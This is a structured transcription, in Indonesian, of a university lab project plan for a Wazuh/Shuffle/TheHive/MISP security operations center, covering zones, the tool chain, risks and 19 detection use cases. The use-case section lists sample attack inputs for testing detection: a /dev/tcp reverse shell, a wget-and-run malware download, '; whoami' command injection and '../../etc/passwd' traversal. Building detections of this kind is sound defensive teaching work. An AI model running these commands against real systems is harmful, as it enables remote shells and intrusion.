# CONTEXT.md - Well Architected SOC 323

Dokumen ini adalah transkripsi terstruktur dari Rencana Pelaksanaan Proyek (RPP) **Well Architected SOC 323**. Isi berikut adalah rencana yang tertulis pada RPP, bukan bukti bahwa seluruh rencana sudah terimplementasi atau teruji.

Format RPP: No.FO.8.6.1-V1, 3 November 2023.

## Identitas proyek

| Item | Isi |
|---|---|
| Nomor ID | PBL RKS-323 |
| Pengusul proyek | Maidel Fani, S.Pd., M.Kom |
| Manajer proyek | Agus Fatulloh, S.T., M.T |
| Judul proyek | Well Architected SOC 323 |
| Luaran | Product Monitoring, Security Validation & Automation Platform, Laporan Akhir, Poster, Video Demo dan Video Presentasi |
| Sponsor | - |
| Biaya | Rp0 |
| Klien/Pelanggan | Agus Fatulloh, S.T., M.T |
| Waktu | 1 semester / 14 minggu / Semester Ganjil TA 2026/2027 |

## 1. Ruang lingkup

Proyek ini membangun Security Operation Center (SOC) dan mengintegrasikannya dengan sistem otomasi Security Orchestration, Automation, and Response (SOAR). Karena keterbatasan resource server terpusat, infrastruktur dirancang secara terdistribusi menggunakan 5 laptop anggota tim yang dihubungkan oleh VPN Mesh Tailscale.

### Cakupan pekerjaan (in-scope)

Fokus utama proyek adalah mengimplementasikan kemampuan deteksi dan respons insiden dengan rincian berikut:

1. Merancang segmentasi jaringan ke dalam 5 zona fungsional yang mencakup 6 subnet, yaitu DMZ, Internal, Server, Database Primary, Database Backup, dan SOC, dengan OPNsense sebagai router dan firewall utama.
2. Menerapkan arsitektur Zero Trust menggunakan Tailscale ACL untuk membatasi akses antar-laptop, serta menggunakan Bastion Host sebagai satu-satunya gerbang manajemen ke zona Database dan Server.
3. Mengumpulkan log secara terpusat menggunakan Wazuh SIEM dari 4 sumber: endpoint Windows, endpoint Linux, Web Server Nginx, dan sensor NIDS Suricata pada OPNsense. Integrasi Cloudflare WAF telah disiapkan dalam bentuk skrip API dan akan dieksekusi setelah domain publik tersedia.
4. Menyusun aturan deteksi mandiri (custom rules) yang dipetakan ke kerangka kerja MITRE ATT&CK, mencakup 19 skenario serangan (use case) yang terbagi ke dalam kategori berikut:
   - Web Application Attacks: SQL Injection, Cross-Site Scripting (XSS), Command Injection, dan Directory Traversal.
   - Network & Perimeter: Port Scanning (Nmap), SSH Brute Force, RDP Brute Force, Malicious IP Connection (MISP), dan ICMP Flood.
   - Windows Endpoint: Deteksi Malware EICAR, Suspicious PowerShell Execution, Failed Logon (Event ID 4625), Privilege Escalation, dan Persistence via New Service.
   - Linux Endpoint: SSH Failed Password, File Integrity Monitoring (FIM) pada `/etc/passwd`, Sudo Abuse, Reverse Shell Detection, dan Cronjob Persistence.
5. Melakukan triase alert dan mengubahnya menjadi tiket insiden menggunakan TheHive.
6. Memasang MISP sebagai basis data Threat Intelligence untuk memperkaya konteks alert sebelum diproses lebih lanjut.
7. Membangun playbook otomatisasi menggunakan Shuffle SOAR untuk mengirimkan notifikasi real-time ke grup Telegram saat terjadi serangan kritis.
8. Menerapkan kendali akses berbasis peran (RBAC) tiga tingkat pada platform SOC: Administrator, Analyst, dan Karyawan/User.

### Batas ruang lingkup (out-of-scope)

Agar pengerjaan tidak melebar dan tetap selaras dengan pembagian mata kuliah PBL, batasan proyek ini adalah:

1. Pengadaan perangkat keras firewall fisik dan konfigurasi infrastruktur jaringan kampus, karena menjadi ranah mata kuliah Internetworking.
2. Pembuatan aplikasi web target dari nol. Web server Nginx di Zona DMZ hanya digunakan sebagai reverse proxy dan target simulasi serangan, karena menjadi ranah Web Fundamental.
3. Pembelian nama domain dan hosting. Ketiadaan domain publik membuat Cloudflare WAF dan Zero Trust Tunnel belum bisa didemonstrasikan secara langsung.
4. Pengujian penetrasi (pentest) mendalam, reverse engineering malware, dan forensik memori tingkat lanjut.
5. Penggelaran sistem langsung ke jaringan produksi kampus atau penggunaan data sensitif di luar lingkungan laboratorium.

## 2. Desain umum

Arsitektur jaringan SOC 323 dirancang dengan mengedepankan prinsip Defense in Depth dan segmentasi Zero Trust. Karena keterbatasan resource server terpusat, seluruh infrastruktur dijalankan secara virtual (VM) di 5 laptop anggota tim yang dihubungkan oleh VPN Mesh Tailscale. OPNsense bertindak sebagai core firewall dan router utama yang membagi jaringan lokal ke dalam beberapa zona terisolasi:

1. **Zona DMZ (VLAN 10):** menampung layanan web Ubuntu Nginx yang sengaja diekspos sebagai target uji.
2. **Zona Internal (VLAN 20):** broadcast domain untuk endpoint pengguna, yaitu Windows 10 dan Linux Client, sebagai sumber pembanding perilaku normal.
3. **Zona Server (VLAN 80):** area khusus yang menampung Windows Server sebagai Domain Controller dan Bastion Host sebagai Jump Server. Sesuai prinsip Zero Trust, semua akses manajemen ke zona lain wajib melewati Bastion Host ini.
4. **Zona Database (VLAN 84 dan 85):** area terisolasi yang menampung Primary DB dan Backup DB PostgreSQL. Zona ini tidak boleh diakses langsung dari luar dan hanya menerima koneksi dari Nginx sebagai aplikasi serta Bastion Host sebagai administrator.
5. **Zona SOC (VLAN 99):** area komando yang diisolasi ketat. Zona ini menampung Wazuh SIEM, Shuffle SOAR, MISP, TheHive, serta VM SOC Analyst. Zona ini hanya menerima kiriman log dari zona lain.

### Alur pengumpulan dan analisis log

Sistem ini menjadikan Wazuh sebagai pusat pengumpulan log utama (SIEM). Proses agregasi log dilakukan dengan dua metode:

1. Wazuh Agent dipasang di seluruh endpoint, yaitu Windows Server, Windows Client, Linux Client, Web DMZ, Database, dan Bastion Host, untuk menarik log internal sistem.
2. OPNsense, yang juga menjalankan NIDS Suricata, mengirimkan log firewall dan log deteksi intrusinya secara real-time menggunakan protokol Syslog.

Seluruh lalu lintas log dikirim melintasi jaringan aman Tailscale menuju Zona SOC.

Di dalam Zona SOC, alur kerja dianalisis dan diotomatisasi secara berurutan. Saat Wazuh mendeteksi anomali, seperti Brute Force atau SQL Injection, berdasarkan aturan kustom yang telah dibuat, Wazuh tidak langsung mengirimkannya ke analis. Wazuh memicu webhook ke Shuffle yang bertindak sebagai mesin orkestrasi SOAR. Shuffle kemudian menjalankan playbook otomatisnya:

1. melakukan pengayaan data (enrichment) dengan mengecek reputasi IP penyerang ke MISP sebagai Threat Intelligence;
2. membuat tiket penanganan insiden secara otomatis di platform TheHive;
3. mengirimkan notifikasi peringatan real-time ke tim operasional melalui Bot Telegram.

## 3. Konstruksi produk

Platform Security Operations Center (SOC) 323 dibangun di atas arsitektur jaringan terdistribusi menggunakan 5 laptop yang dihubungkan oleh VPN Mesh Tailscale. Seluruh sistem menggunakan tumpukan perangkat lunak open-source yang diorkestrasi untuk mendeteksi, melakukan triase, dan merespons insiden secara otomatis. Pengujian dirancang menggunakan pemetaan MITRE ATT&CK dengan 19 skenario serangan. Empat di antaranya, yaitu SQL Injection, Brute Force, EICAR, dan Port Scanning, menjadi fokus demonstrasi utama.

### 3.1 Rincian segmentasi jaringan dan endpoint

Infrastruktur berjalan di atas lingkungan virtualisasi VMware yang tersebar di lima perangkat keras. OPNsense bertindak sebagai core firewall dan router pusat yang mengatur lalu lintas antar-VLAN. Jaringan dibagi menjadi beberapa zona dengan alokasi IP VLSM yang spesifik untuk meminimalisir lateral movement:

- **Zona DMZ (VLAN 10 - 192.168.10.0/27):** area Demilitarized Zone yang mengekspos layanan web target Ubuntu Nginx. Server ini bertugas menghasilkan log akses `access.log` dan galat `error.log` sebagai bahan analisis.
- **Zona Internal (VLAN 20 - 192.168.20.0/25):** area simulasi pengguna akhir. Zona ini berisi Windows 10 Client dan Linux Client yang berfungsi sebagai sumber pembanding perilaku normal.
- **Zona Server (VLAN 80 - 192.168.80.0/27):** area khusus tempat Windows Server 2025 beroperasi sebagai Domain Controller (Active Directory). Zona ini juga menampung Bastion Host yang menjadi satu-satunya pintu masuk manajemen berdasarkan prinsip Zero Trust.
- **Zona Database (VLAN 84 dan 85):** area terisolasi untuk PostgreSQL. Zona ini terdiri dari Primary DB pada 192.168.84.0/27 dan Backup DB pada 192.168.85.0/27. Zona ini dilarang diakses langsung dari luar dan hanya menerima koneksi dari aplikasi web serta Bastion Host.
- **Zona SOC (VLAN 99 - 192.168.99.0/27):** pusat komando keamanan. Zona ini menerima kiriman log dari seluruh zona lain dan mengoperasikan seluruh alat pertahanan siber.

**Posisi attacker:** Kali Linux tidak ditempatkan di VLAN lokal. Attacker disimulasikan berada di jaringan eksternal (Internet) dan melancarkan serangan menembus perimeter dari luar jaringan Tailscale.

### 3.2 Penjelasan tumpukan alat SOC

Seluruh alat di dalam Zona SOC terintegrasi membentuk satu rantai alur kerja otomatis:

- **OPNsense dan Suricata (Firewall dan NIDS):** penjaga gerbang antar-VLAN, penyedia waktu terpusat (NTP Server), dan sensor jaringan. Suricata berjalan di dalamnya untuk mendeteksi aktivitas mencurigakan seperti port scanning atau eksploitasi jaringan.
- **Tailscale dan Bastion Host (Zero Trust):** jaringan VPN Mesh yang mengamankan komunikasi antar-laptop, dikombinasikan dengan Bastion Host sebagai Jump Server untuk mencegah akses langsung ke Database dan Server.
- **Wazuh (SIEM dan Log Management):** jantung operasi versi 4.14.x. Wazuh bertugas mengumpulkan log dari Wazuh Agent pada Windows, Linux, Nginx, dan Bastion, serta Syslog dari OPNsense, lalu mencocokkannya dengan aturan deteksi kustom untuk memunculkan alert.
- **MISP (Threat Intelligence):** basis data ancaman eksternal. Saat Wazuh mendeteksi anomali, MISP digunakan untuk mengecek reputasi IP penyerang sebagai IoC enrichment.
- **Shuffle (SOAR / Otomasi Respons):** mesin orkestrasi. Shuffle menerima webhook dari Wazuh, mengeksekusi playbook secara visual, dan bertindak sebagai hub yang menghubungkan Wazuh, MISP, TheHive, dan Telegram.
- **TheHive (Manajemen Insiden):** platform triase. TheHive menerima tiket insiden otomatis dari Shuffle agar analis dapat melakukan investigasi lebih lanjut.
- **Telegram Bot (Notifikasi):** kanal eskalasi peringatan real-time untuk insiden dengan tingkat keparahan tinggi, yaitu Level 10+.

#### Catatan pemilihan Shuffle

Tim SOC 323 memilih Shuffle untuk menggantikan Cortex sebagai mesin SOAR dengan pertimbangan berikut.

Kelebihan yang didapat:

1. **Orkestrasi visual:** playbook dirancang dengan antarmuka blok dan panah, sehingga analis lebih mudah merangkai logika tanpa coding manual.
2. **Integrasi terpusat:** satu workflow di Shuffle mampu mengeksekusi webhook Wazuh, pengayaan MISP, pembuatan tiket TheHive, dan notifikasi Telegram secara simultan.

Konsekuensi:

1. Kehilangan analyzers bawaan Cortex, seperti VirusTotal, untuk pengayaan instan.
2. Integrasi API harus dilakukan secara manual, termasuk parsing JSON, sehingga tim harus memverifikasi konfigurasi secara mandiri tanpa bantuan plug-and-play dari Cortex.

### 3.3 Use case

Pengujian sistem dirancang menggunakan pendekatan pemetaan MITRE ATT&CK, dengan total 19 skenario serangan yang dibagi ke dalam empat kategori utama: Web Application, Network, Windows, dan Linux. Untuk keperluan demonstrasi fase PBL, RPP menyebut tim memprioritaskan 4 use case utama yang telah teruji end-to-end, dari deteksi hingga otomasi notifikasi. Pernyataan status pengujian tersebut adalah isi RPP dan tetap perlu dibuktikan dengan bukti pengujian aktual.

#### UC-01: Serangan Aplikasi Web (SQL Injection)

- **Target dan log:** Web Server Nginx di Zona DMZ. Wazuh memantau log akses Nginx `access.log`.
- **Cara uji:** attacker dari jaringan eksternal menjalankan sqlmap menembus perimeter Cloudflare/OPNsense menuju web DMZ.
- **Tingkat keparahan:** Tinggi (High).

#### UC-02: Percobaan Masuk Paksa (Brute Force)

- **Target dan log:** layanan SSH di Linux dan RDP di Windows. Wazuh memantau `auth.log` pada Linux dan Event ID 4625 pada Windows.
- **Cara uji:** attacker menggunakan hydra untuk membombardir login ke arah server/klien di Zona Internal.
- **Tingkat keparahan:** Tinggi (High).

#### UC-03: Indikator Malware pada Endpoint

- **Target dan log:** keberadaan berkas atau proses berbahaya di PC Client atau Server. Log bersumber dari fitur File Integrity Monitoring (FIM) Wazuh dan Sysmon.
- **Cara uji:** menempatkan secara manual berkas uji standar EICAR ke dalam host target.
- **Tingkat keparahan:** Kritis (Critical).

#### UC-04: Pemindaian Port (Port Scanning)

- **Target dan log:** aktivitas pengintaian jaringan dari satu alamat IP tertentu. RPP menulis log bersumber dari Suricata dan firewall pfSense.
- **Cara uji:** attacker melakukan scanning menggunakan nmap ke arah Zona DMZ.
- **Tingkat keparahan:** Sedang (Medium).

#### UC-05: Cross-Site Scripting (XSS)

- **Target dan log:** log akses Nginx di Zona DMZ. Wazuh mendeteksi karakter khusus, seperti `<script>`, pada parameter URL.
- **Cara uji:** attacker menyisipkan payload JavaScript berbahaya melalui URL atau form input di web target.
- **Tingkat keparahan:** Sedang (Medium).

#### UC-06: Command Injection

- **Target dan log:** log akses Nginx di Zona DMZ. Wazuh mendeteksi karakter pemisah perintah, seperti `;`, `|`, dan `&&`, pada input web.
- **Cara uji:** attacker memasukkan perintah OS, misalnya `; whoami`, pada form input untuk dieksekusi oleh server.
- **Tingkat keparahan:** Kritis (Critical).

#### UC-07: Directory Traversal

- **Target dan log:** log akses Nginx di Zona DMZ. Wazuh mendeteksi pola path traversal seperti `../../etc/passwd`.
- **Cara uji:** attacker memanipulasi parameter URL untuk mengakses file di luar direktori web root.
- **Tingkat keparahan:** Tinggi (High).

#### UC-08: Malicious IP Connection (Threat Intel)

- **Target dan log:** log koneksi keluar dari endpoint Linux/Windows. Wazuh melakukan query reputasi IP ke MISP.
- **Cara uji:** menjalankan script atau koneksi dari endpoint target menuju IP yang sudah terdaftar sebagai botnet di MISP.
- **Tingkat keparahan:** Kritis (Critical).

#### UC-09: ICMP Flood (Denial of Service)

- **Target dan log:** sensor NIDS Suricata di OPNsense. Wazuh mendeteksi lonjakan paket ICMP (Ping) yang tidak wajar.
- **Cara uji:** attacker menggunakan tools seperti hping3 untuk membanjiri IP target dengan paket ICMP.
- **Tingkat keparahan:** Sedang (Medium).

#### UC-10: Suspicious PowerShell Execution

- **Target dan log:** log Sysmon Event ID 1 atau PowerShell Operational Log di Windows Client/Server.
- **Cara uji:** menjalankan perintah PowerShell yang mencurigakan, misalnya EncodedCommand atau DownloadString.
- **Tingkat keparahan:** Tinggi (High).

#### UC-11: Windows Privilege Escalation

- **Target dan log:** Windows Security Log Event ID 4672. Wazuh memantau pemberian hak istimewa (Special Privileges) kepada user.
- **Cara uji:** memberikan hak akses Administrator atau SeDebugPrivilege kepada user biasa secara ilegal.
- **Tingkat keparahan:** Tinggi (High).

#### UC-12: Persistence via New Service

- **Target dan log:** Windows System Log Event ID 7045. Wazuh mendeteksi pembuatan service baru.
- **Cara uji:** attacker membuat service Windows baru, misalnya menggunakan `sc create`, yang mengarah ke file berbahaya.
- **Tingkat keparahan:** Tinggi (High).

#### UC-13: Account Manipulation

- **Target dan log:** Windows Security Log Event ID 4720 atau 4732. Wazuh memantau pembuatan user baru atau penambahan ke grup Administrator.
- **Cara uji:** attacker membuat user lokal baru atau menaikkan hak akses user yang ada ke level Administrator.
- **Tingkat keparahan:** Tinggi (High).

#### UC-14: File Integrity Monitoring (FIM) pada File Kritis Linux

- **Target dan log:** Wazuh FIM memantau file sistem seperti `/etc/passwd`, `/etc/shadow`, atau `/etc/sudoers`.
- **Cara uji:** melakukan modifikasi manual pada file tersebut, misalnya menambahkan user baru di `/etc/passwd`.
- **Tingkat keparahan:** Kritis (Critical).

#### UC-15: Sudo Abuse

- **Target dan log:** log `/var/log/auth.log` di Linux. Wazuh mendeteksi kegagalan atau penggunaan perintah sudo yang tidak wajar.
- **Cara uji:** user biasa mencoba menjalankan perintah sudo secara berulang atau mencoba mengeksploitasi konfigurasi sudo.
- **Tingkat keparahan:** Tinggi (High).

#### UC-16: Reverse Shell Detection

- **Target dan log:** log process execution atau koneksi jaringan di Linux. Wazuh memantau eksekusi shell `/bin/bash` atau `/bin/sh` yang membuka koneksi TCP keluar.
- **Cara uji:** menjalankan script reverse shell, misalnya `bash -i >& /dev/tcp/IP/Port`, menuju mesin attacker.
- **Tingkat keparahan:** Kritis (Critical).

#### UC-17: Cronjob Persistence

- **Target dan log:** Wazuh FIM memantau direktori `/etc/cron.d/`, `/var/spool/cron/`, atau `/etc/crontab`.
- **Cara uji:** attacker menambahkan entri cronjob baru untuk menjalankan script berbahaya secara berkala.
- **Tingkat keparahan:** Tinggi (High).

#### UC-18: Malicious File Download

- **Target dan log:** log auditd atau pemantauan proses Sysmon di Windows yang mendeteksi eksekusi `wget` atau `curl`.
- **Cara uji:** menjalankan perintah `wget http://ip-berbahaya/malware.sh` dan mengeksekusinya.
- **Tingkat keparahan:** Sedang (Medium).

#### UC-19: SSH Brute Force (Linux Endpoint)

- **Target dan log:** log `/var/log/auth.log` di Linux Client. Wazuh mendeteksi pola `Failed password` berulang dari IP yang sama.
- **Cara uji:** attacker menggunakan hydra khusus ke port 22 (SSH) pada Linux Client.
- **Tingkat keparahan:** Tinggi (High).

## 4. Kebutuhan peralatan/perangkat dan bahan/komponen

### Perencanaan

- **Peralatan/perangkat:** Laptop Anggota Tim dan VMware Workstation Pro, 5 unit. Catatan: kerja mandiri dan virtualisasi lokal.
- **Bahan/komponen:** Canva/Figma dan Google Docs/Microsoft Word, 1 set. Catatan: perancangan topologi dan penyusunan dokumen RPP.

### Desain

- **Peralatan/perangkat:** Laptop Anggota Tim, 5 unit. Catatan: perancangan visual dan arsitektur.
- **Bahan/komponen:** Figma, Canva, dan Google Docs, 1 set. Catatan: desain arsitektur jaringan dan bagan alur kerja.

### Implementasi

- **Peralatan/perangkat:** Laptop Anggota Tim, terpusat di masing-masing anggota, 5 unit. Catatan: RAM 16 GB+, SSD 300 GB+, infrastruktur terdistribusi tanpa server lab fisik.
- **Bahan/komponen:** Ubuntu Server 26.04 LTS, Windows Server 2025, Windows 10 Pro, OPNsense, Tailscale, Docker, Wazuh, Shuffle, MISP, TheHive, dan Suricata, 1 set. Catatan: sistem operasi target, VPN Mesh, kontainer, dan platform SOC.

### Uji coba (testing)

- **Peralatan/perangkat:** Laptop Anggota/VM Attacker Kali Linux, 1 unit. Catatan: attacker disimulasikan berasal dari jaringan eksternal (Internet).
- **Bahan/komponen:** Kali Linux, Nmap, Hydra, Sqlmap, dan Berkas Uji EICAR, 1 set. Catatan: perkakas simulasi serangan dan pengujian 19 use case.

### Evaluasi

- **Peralatan/perangkat:** Smartphone/HP dan Laptop, 5 unit. Catatan: kanal koordinasi dan evaluasi berkala.
- **Bahan/komponen:** Telegram Bot, WhatsApp, Google Docs, dan Microsoft Word, 1 set. Catatan: komunikasi tim, notifikasi alerting, dan penyusunan laporan.

### Finishing

- **Peralatan/perangkat:** Laptop Anggota Tim dan Smartphone, 5 unit. Catatan: pengolahan media dan finalisasi luaran.
- **Bahan/komponen:** GitHub, OBS Studio/CapCut, dan Google Docs/Word, 1 set. Catatan: repositori kode, pembuatan video demo/presentasi, dan laporan akhir.

## 5. Tantangan dan isu

Identifikasi potensi tantangan dan risiko teknis maupun operasional selama pelaksanaan proyek SOC 323 dinilai serta dikendalikan berdasarkan format K3L (HIRARC/IBPR) berikut.

### Risiko 1: Beban resource perangkat keras tinggi

- **Tahapan pekerjaan:** Implementasi dan Konfigurasi.
- **Bahaya:** beban resource perangkat keras tinggi.
- **Risiko (konsekuensi):** keterbatasan RAM/CPU saat menjalankan banyak VM, yaitu Wazuh, Shuffle, OPNsense, dan DB, secara bersamaan di 5 laptop.
- **Nilai risiko:** a = 4, b = 4, a x b = 16.
- **Tingkat risiko:** Ekstrim.
- **Pengendalian risiko:** melakukan tuning JVM Heap pada Wazuh dan Shuffle, menambahkan swap memory, dan membagi beban VM secara merata antar anggota tim.

### Risiko 2: Konflik routing dan IP

- **Tahapan pekerjaan:** Implementasi Jaringan.
- **Bahaya:** konflik routing dan IP.
- **Risiko (konsekuensi):** Tailscale Subnet Router bentrok dengan IP lokal VMware, menyebabkan VM tidak bisa saling ping (RTO).
- **Nilai risiko:** a = 3, b = 4, a x b = 12.
- **Tingkat risiko:** Tinggi.
- **Pengendalian risiko:** menerapkan rute statis /32 yang spesifik, menonaktifkan Block Private Networks di OPNsense, dan menyamakan Interface Metric di Windows.

### Risiko 3: Koneksi terputus / VM crash

- **Tahapan pekerjaan:** Pengumpulan Log.
- **Bahaya:** koneksi terputus / VM crash.
- **Risiko (konsekuensi):** kehilangan data log jika laptop anggota mati atau agen terputus dari Tailscale.
- **Nilai risiko:** a = 3, b = 4, a x b = 12.
- **Tingkat risiko:** Tinggi.
- **Pengendalian risiko:** mengaktifkan pemantauan status agen Wazuh secara berkala, mengonfigurasi buffer lokal pada agen, dan menjadwalkan snapshot VMware.

### Risiko 4: Desinkronisasi waktu (clock drift)

- **Tahapan pekerjaan:** Pengumpulan Log.
- **Bahaya:** desinkronisasi waktu (clock drift).
- **Risiko (konsekuensi):** ketidaksesuaian waktu antar-VM yang merusak akurasi korelasi log dan menyebabkan agen Wazuh disconnected.
- **Nilai risiko:** a = 3, b = 4, a x b = 12.
- **Tingkat risiko:** Tinggi.
- **Pengendalian risiko:** menjadikan OPNsense sebagai NTP Server terpusat via Chrony, serta menonaktifkan fitur sinkronisasi waktu bawaan VMware Tools.

### Risiko 5: Penyetelan aturan kurang presisi

- **Tahapan pekerjaan:** Pengujian dan Operasi.
- **Bahaya:** penyetelan aturan kurang presisi.
- **Risiko (konsekuensi):** alert fatigue (spam notifikasi) pada kanal Telegram akibat tingkat false positive yang tinggi.
- **Nilai risiko:** a = 3, b = 3, a x b = 9.
- **Tingkat risiko:** Tinggi.
- **Pengendalian risiko:** menerapkan filter tingkat keparahan (Severity Level) 10+ pada integrasi Wazuh ke Shuffle dan melakukan tuning custom rules secara berkala.

### Risiko 6: Penumpukan beban kerja

- **Tahapan pekerjaan:** Manajemen Proyek.
- **Bahaya:** penumpukan beban kerja.
- **Risiko (konsekuensi):** pengerjaan 19 use case dan penyusunan runbook menumpuk di akhir semester.
- **Nilai risiko:** a = 3, b = 4, a x b = 12.
- **Tingkat risiko:** Tinggi.
- **Pengendalian risiko:** membagi pengerjaan ke dalam target mingguan yang terukur dan memprioritaskan 4 use case utama untuk kebutuhan demonstrasi.

### Risiko 7: Konflik versi / overwrite

- **Tahapan pekerjaan:** Kolaborasi Tim.
- **Bahaya:** konflik versi / overwrite.
- **Risiko (konsekuensi):** konflik penimpaan konfigurasi atau skrip saat anggota tim bekerja secara paralel dari lokasi berbeda.
- **Nilai risiko:** a = 3, b = 3, a x b = 9.
- **Tingkat risiko:** Tinggi.
- **Pengendalian risiko:** menggunakan repositori Git (GitHub) bersama untuk version control skrip/aturan dan mendokumentasikan setiap perubahan arsitektur sebelum di-apply.

## 6. Estimasi waktu pekerjaan

| Fase/proses | Uraian pekerjaan | Estimasi waktu | Catatan |
|---|---|---:|---|
| Minggu 1 (Fase 1 - Perencanaan) | Pembentukan tim, pembagian peran operasional, dan analisis Panduan Proyek SOC RKS301 | 8 jam | Kerja mandiri dan koordinasi awal |
| Minggu 2 (Fase 1 - Perencanaan) | Perancangan peta zona jaringan (VLSM), skema IP/Tailscale, dan penetapan matriks RBAC 3 tingkat | 10 jam | Penyusunan skema arsitektur dan hak akses |
| Minggu 3 (Fase 2 - Desain) | Deklarasi alat dan versi, komparasi kritis Shuffle vs Cortex, serta perumusan 10 KPI terukur | 12 jam | Perancangan detail teknis dan kriteria KPI |
| Minggu 4 (Fase 2 - Desain) | Penyelesaian dan penyerahan rancangan SOC (peta zona, matriks RBAC, deklarasi alat, daftar KPI) | 10 jam | Target Milestone 1 (M1) |
| Minggu 5 (Fase 3 - Implementasi) | Pemasangan platform SIEM Wazuh di Zona SOC dan verifikasi penerimaan log minimal dari 1 sumber | 14 jam | Target Milestone 2 (M2) |
| Minggu 6 (Fase 3 - Implementasi) | Pemasangan agen Wazuh di seluruh host, penyamaan waktu NTP terpusat via OPNsense, dan pengaturan retensi log 7 hari | 12 jam | Konfigurasi agen, Chrony/NTP, dan retensi log |
| Minggu 7 (Fase 3 - Implementasi) | Evaluasi Tengah Semester: agregasi terpusat dari 4 sumber log, sinkronisasi NTP, dan uji pencarian log | 12 jam | Target Milestone 3 (M3) |
| Minggu 8 (Fase 4 - Uji Coba) | Penulisan aturan deteksi mandiri dan pengujian UC-01 (Serangan Web SQL Injection via sqlmap) | 10 jam | Testing Use Case 01 |
| Minggu 9 (Fase 4 - Uji Coba) | Penulisan aturan deteksi mandiri UC-02 (Brute Force SSH/RDP via Hydra) dan analisis false positive | 10 jam | Testing Use Case 02 dan tuning aturan |
| Minggu 10 (Fase 3 dan 4 - Implementasi dan Testing) | Integrasi Threat Intelligence (MISP) dan pengayaan IoC kontekstual pada alert Wazuh dan TheHive | 12 jam | Pengayaan data ancaman |
| Minggu 11 (Fase 4 - Uji Coba) | Penulisan aturan deteksi mandiri untuk UC-03 (Uji EICAR/Sysmon) dan UC-04 (Pemindaian Port Nmap via Suricata), serta penyusunan 15 use case tambahan (MITRE ATT&CK) | 12 jam | Testing Use Case 03 dan 04, pemetaan 19 UC |
| Minggu 12 (Fase 5 - Evaluasi dan Respons) | Konfigurasi Shuffle SOAR workflow, pembuatan tiket TheHive, notifikasi Bot Telegram, dan penyusunan 2 Runbook IR | 12 jam | Otomasi respons SOAR dan Runbook IR |
| Minggu 13 (Fase 5 - Evaluasi/Operasi dan Respons) | Penyerahan use case deteksi lengkap, triase/tiket insiden, Threat Intel, Runbook IR, dan respons otomatis teruji | 14 jam | Target Milestone 4 (M4) |
| Minggu 14 (Fase 6 - Finishing/Dokumentasi) | Demonstrasi menyeluruh platform SOC, dasbor/metrik, Laporan Akhir, Poster, Video Demo dan Presentasi | 16 jam | Target Milestone 5 (M5) |

## 7. Biaya proyek (biaya bahan dan peralatan)

Rincian fase/proses, uraian pekerjaan, perkiraan biaya, dan catatan pada tabel biaya RPP masih kosong atau ditandai `...`.

**Total biaya: Rp0.00.**

## 8. Tim proyek (dosen, laboran dan/atau mahasiswa)

| No | Nama | NIK/NIM | Program studi / peran |
|---:|---|---:|---|
| 1 | Andy Triwinarko, S.T., M.T., Ph.D | 105038 | Dosen |
| 2 | Nelmiawati, B.CS., M.Comp.Sc | 115148 | Dosen |
| 3 | Maidel Fani, S.Pd., M.Kom. | 117192 | Dosen |
| 4 | Antoni Haikal, S.ST., M.T | 122276 | Dosen |
| 5 | Muhammad Idris, S.Tr | 122283 | Dosen |
| 6 | Hajrul Khaira, S.Tr.Kom | 220315 | Laboran |
| 7 | Luki Aswar, M.Pd. | 124316 | Dosen |
| 8 | Muhammad Juni Beddu, DR., Lc., MA. | - | Dosen |
| 9 | Yudha Pratama | 4332501045 | Ketua Tim dan SOC Engineer |
| 10 | Pedro Juanda Sebayang | 4332501040 | Backend dan Database Admin |
| 11 | Ihsan Alfareno | 4332501048 | Network Security dan SOC Analyst |
| 12 | Ripasha Alvarisi Lirawanda | 4332501054 | System Analyst dan Penetration Tester |
| 13 | Intan Sri Diana | 4332501057 | Frontend dan DMZ Admin |

### Pembagian tugas mahasiswa

- **Yudha Pratama (4332501045), Ketua Tim dan SOC Engineer:** perancangan arsitektur topologi terdistribusi (Tailscale dan Zero Trust), instalasi dan tuning Wazuh SIEM, deployment Shuffle SOAR, integrasi API Cloudflare (Fase 2), serta koordinasi tim.
- **Pedro Juanda Sebayang (4332501040), Backend dan Database Admin:** deployment PostgreSQL Primary dan Backup, konfigurasi replikasi database, setup Bastion Host (Jump Server), dan konfigurasi routing Tailscale pada VM Database.
- **Ihsan Alfareno (4332501048), Network Security dan SOC Analyst:** konfigurasi OPNsense (Firewall, NAT, ACL antar-VLAN), setup Subnet Router Tailscale, konfigurasi NIDS Suricata, serta deployment MISP dan TheHive.
- **Ripasha Alvarisi Lirawanda (4332501054), System Analyst dan Penetration Tester:** deployment Windows Server 2025 (Active Directory, GPO), Windows 10 Client, Kali Linux, dan eksekusi simulasi serangan (Nmap, Hydra, Sqlmap) untuk pengujian 19 use case.
- **Intan Sri Diana (4332501057), Frontend dan DMZ Admin:** deployment Nginx Web Server di Zona DMZ, perancangan UI/UX web target, konfigurasi Linux Client, serta instalasi Wazuh Agent pada layanan web.

## 9. Ruang kerja (workspace)/laboratorium/workshop

- Lab TA 10.4.
- Online (asinkron).

## 10. Mata kuliah, capaian pembelajaran, dan capaian pembelajaran mata kuliah yang terlibat

### 10.1 Dasar Operasi Keamanan Siber (RKS301)

**Capaian Pembelajaran:** Mahasiswa dapat memahami dan menerapkan prinsip dasar operasi Security Operations Center (SOC) mencakup segmentasi jaringan dan sumber log, pengumpulan log terpusat, deteksi insiden, triase alert dan manajemen tiket, threat intelligence, respons insiden, notifikasi dan visualisasi, serta kendali akses berbasis peran.

**Capaian Pembelajaran Mata Kuliah:**

1. Mahasiswa dapat merancang arsitektur jaringan SOC yang tersegmentasi (minimal tiga zona) beserta aturan lintas zona dan sumber log yang dipantau (host Linux, host/server web Windows, perangkat jaringan/firewall, dan aplikasi web).
2. Mahasiswa dapat menjelaskan ancaman siber, metodologi serangan, dan indikator kompromi (IoC) yang menjadi dasar deteksi dan pemantauan SOC.
3. Mahasiswa dapat menerapkan kendali akses berbasis peran (RBAC) pada platform SOC dengan minimal tiga peran dan membuktikannya melalui uji akses negatif.
4. Mahasiswa dapat mengonfigurasi notifikasi dengan penyaringan tingkat keparahan serta dashboard yang memuat minimal empat metrik operasional SOC.
5. Mahasiswa dapat menerapkan pengumpulan log terpusat dari seluruh sumber log ke satu penyimpanan yang dapat dicari, dengan sinkronisasi waktu (NTP) dan kebijakan retensi.
6. Mahasiswa dapat mengembangkan aturan deteksi sendiri untuk minimal tiga use case (serangan aplikasi web, brute force otentikasi, dan indikator malware/anomali host), mengujinya secara positif dan negatif, serta mengelola triase alert menjadi tiket insiden termasuk penyetelan false positive.
7. Mahasiswa dapat mengintegrasikan sumber threat intelligence eksternal untuk memperkaya minimal satu use case deteksi.
